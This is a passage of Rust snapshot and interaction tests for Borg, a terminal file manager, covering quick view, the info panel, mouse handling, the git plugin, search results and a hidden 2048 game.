    let mut narrow = stage_with_one_copy_at(GridSize { cols: 50, rows: 20 })?;
    let shown = narrow.started + Duration::from_secs(1);
    let buffer = narrow.render(shown)?;
    ensure_text(&buffer, "✓ Copied 1 file · Alt-G Open · Alt-X Close [×]")?;
    ensure_closes_by_its_mark(&mut narrow, &buffer, shown)?;
    check("job_toast_line", &narrow, buffer)
}

fn left_click(column: u16, row: u16) -> crossterm::event::MouseEvent {
    crossterm::event::MouseEvent {
        column,
        row,
        kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
        modifiers: KeyModifiers::NONE,
    }
}

/// A click on the toast's close mark closes it, and a click beside the mark leaves it.
fn ensure_closes_by_its_mark(stage: &mut Stage, buffer: &Buffer, now: Instant) -> Result<()> {
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let (column, row) = shot.find("[×]").context("the toast's close mark")?;
    let beside = borg_ui::toast_mouse(&stage.state, left_click(column - 1, row), now);
    anyhow::ensure!(beside.is_none(), "a click beside the mark is left to what lies under it: {beside:?}");
    let job = stage.state.toasts.first().context("the toast")?.job;
    let closed = borg_ui::toast_mouse(&stage.state, left_click(column + 1, row), now);
    let Some(close @ Msg::Pointer(borg_core::Pointer::CloseToast(closes))) = closed else {
        anyhow::bail!("the mark closes its toast: {closed:?}")
    };
    anyhow::ensure!(closes == job, "the mark closes its own toast");
    borg_core::update(&mut stage.state, close, now);
    anyhow::ensure!(stage.state.toasts.is_empty(), "the toast is gone");
    Ok(())
}

fn stage_with_one_copy() -> Result<Stage> {
    stage_with_one_copy_at(GridSize { cols: 120, rows: 30 })
}

fn stage_with_one_copy_at(size: GridSize) -> Result<Stage> {
    let mut stage = stage_with(size, Motion::STILL, NO_HIDDEN)?;
    let id = running_copy(&mut stage)?;
    let done = borg_jobs::Outcome::Done { done: borg_jobs::Totals { files: 1, bytes: 310 }, skipped: 0 };
    stage.send(Msg::Job { id, event: borg_jobs::Event::Finished(done) });
    Ok(stage)
}

fn peek(stage: &mut Stage, aside: borg_core::Aside, peek: borg_core::Peek) -> Result<()> {
    let panel = stage.state.active_panel();
    let Some(borg_core::Row::Entry(entry)) = panel.hovered() else { anyhow::bail!("the cursor must be on an entry") };
    let path = panel.dir().join(&entry.name);
    stage.send(Msg::Peeked(borg_core::Peeked { aside, path, at: None, peek }));
    Ok(())
}

fn hover(stage: &mut Stage, name: &str) {
    stage.send(key(KeyCode::Home));
    while stage.state.active_panel().hovered_entry().is_none_or(|entry| entry.name != name) {
        stage.send(key(KeyCode::Down));
    }
}

#[test]
fn quick_view_shows_text_folders_and_pictures() -> Result<()> {
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    hover(&mut stage, "Cargo.toml");
    stage.send(ctrl('q'));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Quick view")?;
    let manifest = ["[package]", "name = \"borg\"", "version = \"0.1.0\"", "", "[dependencies]", "ratatui = \"0.30\""];
    peek(
        &mut stage,
        borg_core::Aside::QuickView,
        borg_core::Peek::Text(borg_view::Pager::for_path(
            std::sync::Arc::new(manifest.join("\n").into_bytes()),
            std::path::Path::new("Cargo.toml"),
            43,
            15,
        )?),
    )?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Quick view · Cargo.toml")?;
    ensure_text(&buffer, "ratatui = \"0.30\"")?;
    check("quick_view_text", &stage, buffer)?;

    hover(&mut stage, "src");
    let entries = vec![
        entry("ui", EntryKind::Dir, 4096, RECENT, false),
        entry("main.rs", EntryKind::File, 2_048, RECENT, false),
        entry("lib.rs", EntryKind::File, 12_288, RECENT, false),
    ];
    let folder = borg_core::Peek::Folder { folders: 1, files: 2, bytes: 14_336, entries };
    peek(&mut stage, borg_core::Aside::QuickView, folder)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 folder · 2 files · 14K")?;
    check("quick_view_folder", &stage, buffer)?;

    hover(&mut stage, "README.md");
    stage.pixels = borg_ui::Pixels::Pictures;
    let image =
        borg_core::Image { picture: sunset(320, 180)?, original: (3840, 2160), format: "jpg", bytes: 2_411_724 };
    peek(&mut stage, borg_core::Aside::QuickView, borg_core::Peek::Picture(image))?;
    let (buffer, placements) = stage.compose(stage.started)?;
    anyhow::ensure!(placements.len() == 1, "the picture is placed once, got {placements:?}");
    ensure_text(&buffer, "3840×2160 · JPG · 2.3M")?;
    stage.send(key(KeyCode::F(8)));
    let (_, placements) = stage.compose(stage.started)?;
    anyhow::ensure!(placements.is_empty(), "a dialog hides the picture when cells cannot cover it");
    Ok(())
}

#[test]
fn quick_view_shows_a_binary_as_hex_rows_and_h_shows_its_text() -> Result<()> {
    let files = vec![
        entry("bin", EntryKind::Dir, 4096, RECENT, false),
        entry("image.bin", EntryKind::File, binary_sample().len() as u64, RECENT, false),
        entry("notes.txt", EntryKind::File, 310, OLD, false),
    ];
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, files, CLOCK)?;
    hover(&mut stage, "image.bin");
    stage.send(ctrl('q'));
    let path = std::path::Path::new("image.bin");
    let pager = borg_view::Pager::for_path(std::sync::Arc::new(binary_sample()), path, 43, 15)?;
    peek(&mut stage, borg_core::Aside::QuickView, borg_core::Peek::Text(pager))?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "0000  42 4f 52 47 49 4d 47 00  BORGIMG.")?;
    ensure_text(&buffer, "Tab focus · F7 find · h text")?;
    check("quick_view_hex", &stage, buffer)?;

    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Char('h'))).send(key(KeyCode::Tab));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Tab focus · F7 find · w wrap")?;
    Ok(())
}

#[test]
fn quick_view_marks_its_matches_and_says_when_there_are_none() -> Result<()> {
    let mut stage = stage(GridSize { cols: 110, rows: 22 }, Motion::STILL)?;
    hover(&mut stage, "build.sh");
    stage.send(ctrl('q'));
    let script = [
        "#!/bin/sh",
        "set -eu",
        "",
        "echo \"building borg\"",
        "cargo fmt --all --check",
        "cargo clippy --workspace -- -D warnings",
        "cargo test --workspace",
        "cargo build --release",
        "",
        "mkdir -p dist",
        "cp target/release/borg dist/",
        "tar -czf dist/borg.tar.gz -C dist borg",
        "echo \"done\"",
    ];
    let path = std::path::Path::new("build.sh");
    let pager = borg_view::Pager::for_path(std::sync::Arc::new(script.join("\n").into_bytes()), path, 43, 15)?;
    peek(&mut stage, borg_core::Aside::QuickView, borg_core::Peek::Text(pager))?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::F(7)));
    for msg in chars("cargo") {
        send_and_search(&mut stage, msg);
    }
    send_and_search(&mut stage, key(KeyCode::Enter));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2 of 4")?;
    ensure_text(&buffer, "Focused · Tab back · 100% · F7 find · w wrap")?;
    ensure_no_text(&buffer, "Tab focus")?;
    check("quick_view_find", &stage, buffer)?;

    for msg in chars(" bench") {
        send_and_search(&mut stage, msg);
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "No matches")?;
    check("quick_view_find_no_match", &stage, buffer)?;

    for _ in " bench".chars() {
        send_and_search(&mut stage, key(KeyCode::Backspace));
    }
    send_and_search(&mut stage, key(KeyCode::Esc));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Focused · Tab back · 100% · 1 of 4 ")?;
    ensure_no_text(&buffer, "Tab focus")?;
    stage.send(key(KeyCode::Tab));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "100% · Tab focus · 1 of 4 · n next · N previous")?;
    Ok(())
}

#[test]
fn info_panel_lists_file_facts() -> Result<()> {
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    hover(&mut stage, "build.sh");
    stage.send(ctrl('l'));
    let facts = borg_core::Facts {
        nature: borg_core::Nature::File,
        size: 310,
        permissions: 0o755,
        owner: "me".into(),
        group: "staff".into(),
        modified: at(RECENT),
        accessed: at(RECENT),
        created: at(OLD),
        inode: 1_234_567,
        links: 1,
        items: None,
        disk: Some((128_849_018_880, 499_963_174_912)),
        backup: None,
        drive: Some(borg_drives::Facts {
            drive: borg_drives::Drive {
                id: "disk1".into(),
                kind: borg_drives::DriveKind::SolidState,
                filesystem: "apfs".into(),
                clones: true,
            },
            rates: borg_drives::Rates { read: 2_400 * MIB, write: 1_800 * MIB },
            measured: true,
            asks: false,
        }),
    };
    peek(&mut stage, borg_core::Aside::Info, borg_core::Peek::Info(facts))?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "rwxr-xr-x 0755")?;
    ensure_text(&buffer, "me:staff")?;
    ensure_text(&buffer, "120G of 466G")?;
    ensure_text(&buffer, "SSD · apfs · measured speed")?;
    ensure_text(&buffer, "reads 2.3G/s, writes 1.8G/s")?;
    ensure_text(&buffer, "Borg starts them at once")?;
    check("info_panel", &stage, buffer)
}

#[test]
fn typed_multiline_commands_share_the_prompt_area_with_history() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let before = stage.state.layout(stage.started).panels[0].height;
    stage.shell(b"\x1b[20;1H\x1b]133;A\x07$ \x1b]133;B\x07for file in *.log; do");
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Enter, KeyModifiers::SHIFT)));
    stage.shell(b"\r\n    gzip \"$file\"\r\ndone");
    let buffer = stage.render(stage.started)?;
    assert!(stage.state.overlay.is_none());
    assert_eq!(stage.state.layout(stage.started).panels[0].height, before - 2);
    ensure_text(&buffer, "for file in *.log; do")?;
    ensure_text(&buffer, "done")?;
    check("inline_multiline_prompt", &stage, buffer)
}

#[test]
#[ignore = "timing report, run with --ignored --nocapture"]
fn frame_cost() -> Result<()> {
    let big = GridSize { cols: 220, rows: 60 };
    for id in ["midnight", "neon", "paper"] {
        let mut stage = stage(big, Motion::LOCAL)?;
        select_theme(&mut stage, id);
        let rounds = 60u32;
        let start = std::time::Instant::now();
        for i in 0..rounds {
            stage.send(key(if i % 2 == 0 { KeyCode::Down } else { KeyCode::Up }));
            stage.render(stage.started + Duration::from_secs(5))?;
        }
        let plain = start.elapsed() / rounds;
        stage.send(key(KeyCode::F(8)));
        let start = std::time::Instant::now();
        for _ in 0..rounds {
            stage.render(stage.started + Motion::LOCAL.fade / 2)?;
        }
        println!("{id}: cursor move {plain:?} per frame, dialog fading {:?} per frame", start.elapsed() / rounds);
    }
    Ok(())
}

#[test]
fn console_history_and_function_alias_hints() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    for n in 1..=60 {
        stage.shell(format!("output line {n:02}\r\n").as_bytes());
    }
    stage.send(ctrl('o'));
    stage.emulator.scroll(borg_term::Scroll::PageUp);
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Borg console")?;
    ensure_text(&buffer, "Shift-End live")?;
    check("console_history", &stage, buffer)?;
    stage.send(ctrl('o')).send(key(KeyCode::Esc));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1Help")?;
    ensure_text(&buffer, "0Quit")?;
    check("function_alias_hint", &stage, buffer)?;
    let later = stage.started + std::time::Duration::from_secs(2);
    stage.send(Msg::Tick);
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "F1Help")?;
    Ok(())
}

#[test]
fn hidden_2048_modal_themes_states_and_resize() -> Result<()> {
    use borg_core::{Game2048, Overlay, SavedGame2048};
    let saved = |cells| SavedGame2048 { version: 1, cells, score: 12340, best: 25600, random: 42, continued: false };
    let cells = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 0, 0, 0, 0, 0, 0];
    let mut stage = stage(GridSize { cols: 100, rows: 32 }, Motion::STILL)?;
    stage.send(key(KeyCode::F(1)));
    for digit in "2048".chars() {
        stage.send(key(KeyCode::Char(digit)));
    }
    assert!(matches!(stage.state.overlay, Some(Overlay::Game2048)));
    stage.state.game2048 = Game2048::restore(saved(cells));
    for theme in ["neon", "classic", "paper"] {
        select_theme(&mut stage, theme);
        let buffer = stage.render(stage.started)?;
        ensure_text(&buffer, "U Undo")?;
        ensure_text(&buffer, "1024")?;
        check(&format!("game2048_{theme}"), &stage, buffer)?;
    }
    select_theme(&mut stage, "neon");
    stage.state.game2048 = Game2048::restore(saved([11, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Enter to keep playing")?;
    check("game2048_won", &stage, buffer)?;
    stage.state.game2048 = Game2048::restore(saved([1, 2, 1, 2, 2, 1, 2, 1, 1, 2, 1, 2, 2, 1, 2, 1]));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "No moves")?;
    check("game2048_over", &stage, buffer)?;
    stage.state.game2048 = Game2048::restore(saved(cells));
    let before = stage.state.game2048.as_ref().unwrap().saved();
    stage.send(Msg::Resize { cols: NARROW.cols, rows: NARROW.rows });
    stage.emulator.resize(GridSize::console(NARROW.cols, NARROW.rows));
    let buffer = stage.render(stage.started)?;
    check("game2048_compact", &stage, buffer)?;
    for (cols, rows) in [(20, 5), (2, 2), (1, 1), (0, 0), (193, 40)] {
        stage.send(Msg::Resize { cols, rows });
        stage.emulator.resize(GridSize::console(cols, rows));
        stage.render(stage.started)?;
        assert_eq!(stage.state.game2048.as_ref().unwrap().saved(), before);
    }
    Ok(())
}

#[test]
fn all_overlays_survive_small_terminal_sizes() -> Result<()> {
    for (cols, rows) in [(193, 40), (64, 18), (20, 5), (2, 2), (1, 1), (0, 0)] {
        for code in [KeyCode::F(1), KeyCode::F(5), KeyCode::F(7), KeyCode::F(8), KeyCode::F(9)] {
            let mut stage = stage(SIZE, Motion::STILL)?;
            stage.send(key(KeyCode::Down)).send(key(code));
            stage.send(Msg::Resize { cols, rows });
            stage.emulator.resize(GridSize::console(cols, rows));
            stage.render(stage.started)?;
        }
    }
    Ok(())
}

#[test]
fn wide_keybar_advertises_function_key_alternatives() -> Result<()> {
    let mut stage = stage(GridSize { cols: 193, rows: 40 }, Motion::STILL)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Esc then 1–9/0 = F1–F10")?;
    check("wide_keybar", &stage, buffer)
}

#[test]
fn mouse_targets_match_the_drawn_menu_and_brief_rows() -> Result<()> {
    use borg_core::{ListingMode, Pointer, Side};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(SIZE, Motion::STILL)?;
    let click = |x, y| MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Left),
        column: x,
        row: y,
        modifiers: KeyModifiers::NONE,
    };
    let hit = |stage: &Stage, x, y| borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started);
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("9Menu").unwrap();
    assert!(matches!(hit(&stage, x, y), Some(Msg::Pointer(Pointer::Action(borg_core::Action::OpenMenuBar)))));
    stage.send(hit(&stage, x, y).unwrap());
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("Options").unwrap();
    assert!(matches!(hit(&stage, x, y), Some(Msg::Pointer(Pointer::Menu(4)))));
    stage.send(hit(&stage, x, y).unwrap());
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("Theme…").unwrap();
    assert!(matches!(hit(&stage, x, y), Some(Msg::Pointer(Pointer::MenuItem(0)))));
    stage.send(key(KeyCode::Esc));
    stage.send(Msg::Pointer(Pointer::Action(borg_core::Action::SetListing(Side::Left, ListingMode::Brief))));
    let rect = stage.state.layout(stage.started).panels[0];
    let row = rect.y + 2;
    assert!(matches!(
        hit(&stage, rect.x + 3, row),
        Some(Msg::Pointer(Pointer::Panel { side: Side::Left, index: 1, .. }))
    ));
    let second = hit(&stage, rect.x + rect.width - 3, row).unwrap();
    let expected = stage.state.active_panel().rows() + 1;
    assert!(matches!(second, Msg::Pointer(Pointer::Panel { index, .. }) if index == expected));
    Ok(())
}

#[test]
fn settings_window_has_checkboxes() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(borg_core::Msg::Pointer(borg_core::Pointer::Action(borg_core::Action::Settings)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "[x] Screensaver when idle")?;
    ensure_text(&buffer, "[x] Return to panels after command")?;
    check("settings_window", &stage, buffer)
}

#[test]
fn dialogs_take_clicks_on_rows_and_key_hints_and_close_when_clicked_beside() -> Result<()> {
    use borg_core::{Action, Overlay, Pointer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(GridSize { cols: 90, rows: 34 }, Motion::STILL)?;
    let event = |kind, (column, row)| MouseEvent { kind, column, row, modifiers: KeyModifiers::NONE };
    let down = MouseEventKind::Down(MouseButton::Left);
    let find = |stage: &mut Stage, text: &str| -> Result<(u16, u16)> {
        let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
        screen.find(text).with_context(|| format!("{text} on screen\n{}", screen.lines().join("\n")))
    };
    let hit = |stage: &Stage, kind, at| borg_ui::mouse_input(&stage.state, event(kind, at), false, stage.started);
    let pressed = |msg: Option<Msg>, code| matches!(msg, Some(Msg::Key(KeyEvent { code: c, .. })) if c == code);
    let tap = |stage: &mut Stage, text: &str| -> Result<Option<Msg>> {
        let at = find(stage, text)?;
        Ok(hit(stage, down, at))
    };

    // Themes: the wheel moves the choice, a click picks a row, a second click keeps it.
    stage.send(Msg::Pointer(Pointer::Action(Action::PickTheme)));
    let scrolled = hit(&stage, MouseEventKind::ScrollDown, (45, 15)).unwrap();
    assert!(matches!(scrolled, Msg::Pointer(Pointer::DialogScroll(1))));
    let paper = stage.state.appearance.choices().iter().find(|c| c.id == "paper").unwrap().name.to_string();
    let at = find(&mut stage, &paper)?;
    let picked = hit(&stage, down, at).unwrap();
    assert!(matches!(picked, Msg::Pointer(Pointer::DialogRow(_))), "{picked:?}");
    stage.send(picked);
    assert!(pressed(hit(&stage, down, at), KeyCode::Enter), "a click on the chosen row keeps it");
    let esc = find(&mut stage, "Esc cancel")?;
    assert!(pressed(hit(&stage, down, esc), KeyCode::Esc));
    stage.send(hit(&stage, down, (0, 1)).unwrap());
    assert!(stage.state.overlay.is_none(), "a click beside the picker closes it");

    // Settings scroll with the wheel; About closes when clicked beside.
    stage.send(Msg::Pointer(Pointer::Action(Action::Settings)));
    assert!(matches!(hit(&stage, MouseEventKind::ScrollUp, (45, 15)), Some(Msg::Pointer(Pointer::DialogScroll(-1)))));
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::F(1)));
    stage.send(hit(&stage, down, (0, 1)).unwrap());
    assert!(stage.state.overlay.is_none(), "a click beside About closes it");

    // Remote hosts: the tabs, the rows and the keys in the border take clicks.
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog { choices: Vec::new(), complete: true });
    let client = |name: &str| borg_core::RemoteClient {
        name: name.into(),
        fingerprint: "aa:bb".into(),
        connections: None,
        key_changed: None,
    };
    stage.send(Msg::RemoteClients(vec![client("dev@laptop"), client("workstation")]));
    assert!(matches!(stage.state.overlay, Some(Overlay::Remotes(ref browser)) if browser.show_clients));
    let row = tap(&mut stage, "workstation")?.unwrap();
    assert!(matches!(row, Msg::Pointer(Pointer::DialogRow(1))), "{row:?}");
    assert!(pressed(tap(&mut stage, "R: refresh")?, KeyCode::Char('r')));
    let hosts = tap(&mut stage, " Hosts ")?;
    assert!(pressed(hosts, KeyCode::Tab), "the Hosts tab switches to the hosts");
    stage.send(key(KeyCode::Esc));

    // Remote access: a click picks a way to connect.
    stage.send(key(KeyCode::F(1))).send(key(KeyCode::Char('c')));
    let pick = tap(&mut stage, "Start Claude Code connected")?.unwrap();
    assert!(matches!(pick, Msg::Pointer(Pointer::DialogRow(1))), "{pick:?}");
    stage.send(pick);
    assert!(matches!(stage.state.overlay, Some(Overlay::Connect(ref connect)) if connect.pick == 1));
    stage.send(key(KeyCode::Esc));

    // 2048: a click toward a side of the board slides the tiles that way.
    stage.send(key(KeyCode::F(1)));
    chars("2048").for_each(|msg| {
        stage.send(msg);
    });
    assert!(matches!(stage.state.overlay, Some(Overlay::Game2048)));
    // The game is centred on the screen: 44 columns by 22 rows from (23, 6).
    assert!(pressed(hit(&stage, down, (25, 17)), KeyCode::Left));
    assert!(pressed(hit(&stage, down, (45, 26)), KeyCode::Down));
    assert!(pressed(hit(&stage, down, (45, 7)), KeyCode::Up));
    Ok(())
}

#[test]
fn markdown_renders_and_source_toggle_is_visible() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let source = b"# Borg guide\n\nA **file manager** with `syntax highlighting`.\n\n- [x] Copy files\n- [ ] Read the guide\n\n```rust\nfn main() {\n    println!(\"Hello, Borg!\");\n}\n```\n\n[Project](https://example.com/borg)\n".to_vec();
    let path = PathBuf::from("/home/me/projects/borg/guide.md");
    let pager = borg_view::Pager::for_path(
        std::sync::Arc::new(source),
        &path,
        usize::from(SIZE.cols),
        usize::from(SIZE.rows - 1),
    )?;
    opened(&mut stage, borg_core::Viewer::new(path, borg_core::Content::Text(pager)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "s source/render")?;
    check("markdown_rendered", &stage, buffer)?;
    stage.send(key(KeyCode::Char('s')));
    let buffer = stage.render(stage.started)?;
    check("markdown_source", &stage, buffer)
}

#[test]
fn multiline_recalled_prompt_keeps_all_rows_visible() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage
        .shell(b"\x1b[20;1H\x1b]133;A\x07$ \x1b]133;B\x07for file in *.rs; do\r\n    printf '%s\\n' \"$file\"\r\ndone");
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "for file in *.rs; do")?;
    ensure_text(&buffer, "done")?;
    check("multiline_prompt", &stage, buffer)
}

#[test]
fn git_plugin_shows_status_and_can_be_disabled() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let dir = stage.state.panels[0].dir().to_path_buf();
    let generation = stage.state.panels[0].generation();
    let repository = borg_git::Repository::parse(
        dir.clone(),
        b"## main\0 M src/main.rs\0A  Cargo.toml\0MM README.md\0?? build.sh\0UU socket\0",
    )?;
    stage.send(Msg::GitStatus { side: borg_core::Side::Left, generation, dir, result: Ok(Some(repository)) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Git main")?;
    check("git_status", &stage, buffer)?;
    stage.state.panels[0].set_mode(borg_core::ListingMode::Brief);
    let buffer = stage.render(stage.started)?;
    check("git_status_brief", &stage, buffer)?;
    stage.state.panels[0].set_mode(borg_core::ListingMode::Full);
    let index = borg_core::menus(&stage.state).iter().position(|menu| menu.title == "Git").unwrap();
    stage.send(Msg::Pointer(borg_core::Pointer::Menu(index)));
    let buffer = stage.render(stage.started)?;
    check("git_menu", &stage, buffer)?;
    stage.state.overlay = Some(borg_core::Overlay::Plugins { selected: 0 });
    let buffer = stage.render(stage.started)?;
    check("plugins_enabled", &stage, buffer)?;
    stage.send(key(KeyCode::Char(' ')));
    let buffer = stage.render(stage.started)?;
    check("plugins_disabled", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    let buffer = stage.render(stage.started)?;
    check("git_disabled_panels", &stage, buffer)
}

#[test]
fn git_and_plugin_windows_survive_tiny_terminals() -> Result<()> {
    for (cols, rows) in [(20, 8), (2, 2), (1, 1), (0, 0)] {
        let mut stage = stage(SIZE, Motion::STILL)?;
        let dir = stage.state.panels[0].dir().to_path_buf();
        let generation = stage.state.panels[0].generation();
        let repository = borg_git::Repository::parse(dir.clone(), b"## a-very-long-branch-name\0MM Cargo.toml\0")?;
        stage.send(Msg::GitStatus { side: borg_core::Side::Left, generation, dir, result: Ok(Some(repository)) });
        stage.send(Msg::Resize { cols, rows });
        stage.emulator.resize(GridSize::console(cols, rows));
        stage.render(stage.started)?;
        stage.state.overlay = Some(borg_core::Overlay::Plugins { selected: 0 });
        stage.render(stage.started)?;
    }
    Ok(())
}

fn collected_stage(size: GridSize) -> Result<Stage> {
    let mut stage = stage(size, Motion::STILL)?;
    let mut first = entry("config.toml", EntryKind::File, 1024, RECENT, false);
    first.source = Some("/workspace/api/config.toml".into());
    let mut second = entry("config.toml", EntryKind::File, 4096, OLD, false);
    second.source = Some("/workspace/web/config.toml".into());
    let mut missing = entry("draft.md", EntryKind::File, 0, OLD, false);
    missing.source = Some("/workspace/archive/draft.md".into());
    missing.missing = true;
    stage.state.result_history[0] = Some(stage.state.panels[0].clone());
    stage.state.panels[0].open_results(
        borg_core::ResultSource::Collection("Release bundle".into()),
        vec![first, second, missing],
        50,
    );
    stage.send(Msg::Resize { cols: size.cols, rows: size.rows });
    stage.state.panels[0].toggle_mark();
    Ok(stage)
}

#[test]
fn virtual_collection_expanded_and_grouped() -> Result<()> {
    let mut stage = collected_stage(GridSize { cols: 132, rows: 28 })?;
    stage.state.panels[0].results.as_mut().unwrap().expanded = true;
    let buffer = stage.render(stage.started)?;
    check("collection_expanded", &stage, buffer)?;
    stage.state.panels[0].group_results(borg_core::ResultGroup::Folder);
    let buffer = stage.render(stage.started)?;
    check("collection_grouped", &stage, buffer)?;
    stage.state.panels[0].filter_results("/web/".into(), false);
    let buffer = stage.render(stage.started)?;
    check("collection_filtered_hidden_marks", &stage, buffer)
}

#[test]
fn virtual_collection_narrow_and_split() -> Result<()> {
    let mut stage = collected_stage(NARROW)?;
    let buffer = stage.render(stage.started)?;
    check("collection_narrow", &stage, buffer)?;
    stage.send(Msg::Resize { cols: SIZE.cols, rows: SIZE.rows });
    stage.state.panels[0].results.as_mut().unwrap().expanded = false;
    let buffer = stage.render(stage.started)?;
    check("collection_split", &stage, buffer)
}

#[test]
fn recursive_search_partial_and_cancelled() -> Result<()> {
    let mut stage = collected_stage(SIZE)?;
    let entries = stage.state.panels[0].entries().to_vec();
    stage.state.panels[0].open_results(
        borg_core::ResultSource::Search {
            request: borg_core::SearchRequest {
                typos: false,
                skip: None,
                root: "/workspace".into(),
                query: "*.toml".into(),
                hidden: false,
                options: Default::default(),
            },
            progress: Box::new(borg_core::SearchProgress {
                visited: 1234,
                errors: 2,
                skipped: 4,
                limited: false,
                cancelled: false,
                ..Default::default()
            }),
        },
        entries,
        51,
    );
    stage.state.panels[0].begin_search(51);
    let buffer = stage.render(stage.started)?;
    check("search_in_progress", &stage, buffer)?;
    stage.send(Msg::Pointer(borg_core::Pointer::Action(borg_core::Action::CancelSearch)));
    let buffer = stage.render(stage.started)?;
    check("search_cancelled", &stage, buffer)
}

/// A finished search below `/workspace` for files containing the whole word `todo`, which
/// found its first match in `handlers.rs`, whose text it returns.
fn contents_results(stage: &mut Stage) -> Result<String> {
    use borg_core::{LineMatch, ResultSource, SearchKind, SearchOptions, SearchProgress, Side};

    let source = (1..=60)
        .map(|i| match i {
            42 => "    // TODO: retry on timeout\n".to_owned(),
            51 => "    let todo = queue.pop();\n".to_owned(),
            _ => format!("    handle(request, {i});\n"),
        })
        .collect::<String>();
    let offset = source.find("TODO").context("the match")? as u64;
    let contents = borg_view::Query { text: "todo".into(), words: true, ..Default::default() };
    let request = borg_core::SearchRequest {
        typos: false,
        skip: None,
        root: "/workspace".into(),
        query: "*".into(),
        hidden: false,
        options: SearchOptions { kind: SearchKind::Files, contents: Some(Box::new(contents)), ..Default::default() },
    };
    let found = |path: &str, size: u64, line: u64, before: &str, found: &str, after: &str| {
        let mut file = entry(path.rsplit('/').next().unwrap_or(path), EntryKind::File, size, RECENT, false);
        file.source = Some(path.into());
        let line = LineMatch { line, offset, before: before.into(), found: found.into(), after: after.into() };
        (file, line)
    };
    stage.state.result_history[0] = Some(stage.state.panels[0].clone());
    stage.state.panels[0].open_results(ResultSource::Search { request, progress: Default::default() }, Vec::new(), 60);
    stage.state.panels[0].begin_search(60);
    let found = vec![
        found("/workspace/api/src/handlers.rs", 2_048, 42, "    // ", "TODO", ": retry on timeout"),
        found("/workspace/web/app.js", 9_310, 7, "  const total = items.length; // ", "todo", " paging"),
        found("/workspace/notes.md", 412, 3, "Ship it once the ", "todo", " list is empty"),
    ];
    stage.send(Msg::Found { side: Side::Left, generation: 60, found });
    let progress = SearchProgress { visited: 214, read: 187, unread: 9, ..Default::default() };
    stage.send(Msg::SearchProgress { side: Side::Left, generation: 60, progress });
    stage.send(Msg::Listed { side: Side::Left, generation: 60, error: None });
    Ok(source)
}

#[test]
fn ctrl_r_in_contents_results_asks_what_replaces_the_text() -> Result<()> {
    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    contents_results(&mut stage)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('r'), KeyModifiers::CONTROL)));
    for msg in chars("fixme") {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Replace \"todo\" in 3 files with:")?;
    check("search_contents_replace", &stage, buffer)?;
    stage.send(Msg::Key(KeyEvent::from(KeyCode::Enter)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Replace every match of \"todo\"")?;
    check("search_contents_replace_confirm", &stage, buffer)
}

#[test]
fn contents_search_dialog_results_and_landings_in_the_viewer_and_editor() -> Result<()> {
    use borg_core::{Action, Pointer};
    use std::sync::Arc;

    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
    stage.send(key(KeyCode::Tab));
    for msg in chars("todo") {
        stage.send(msg);
    }
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
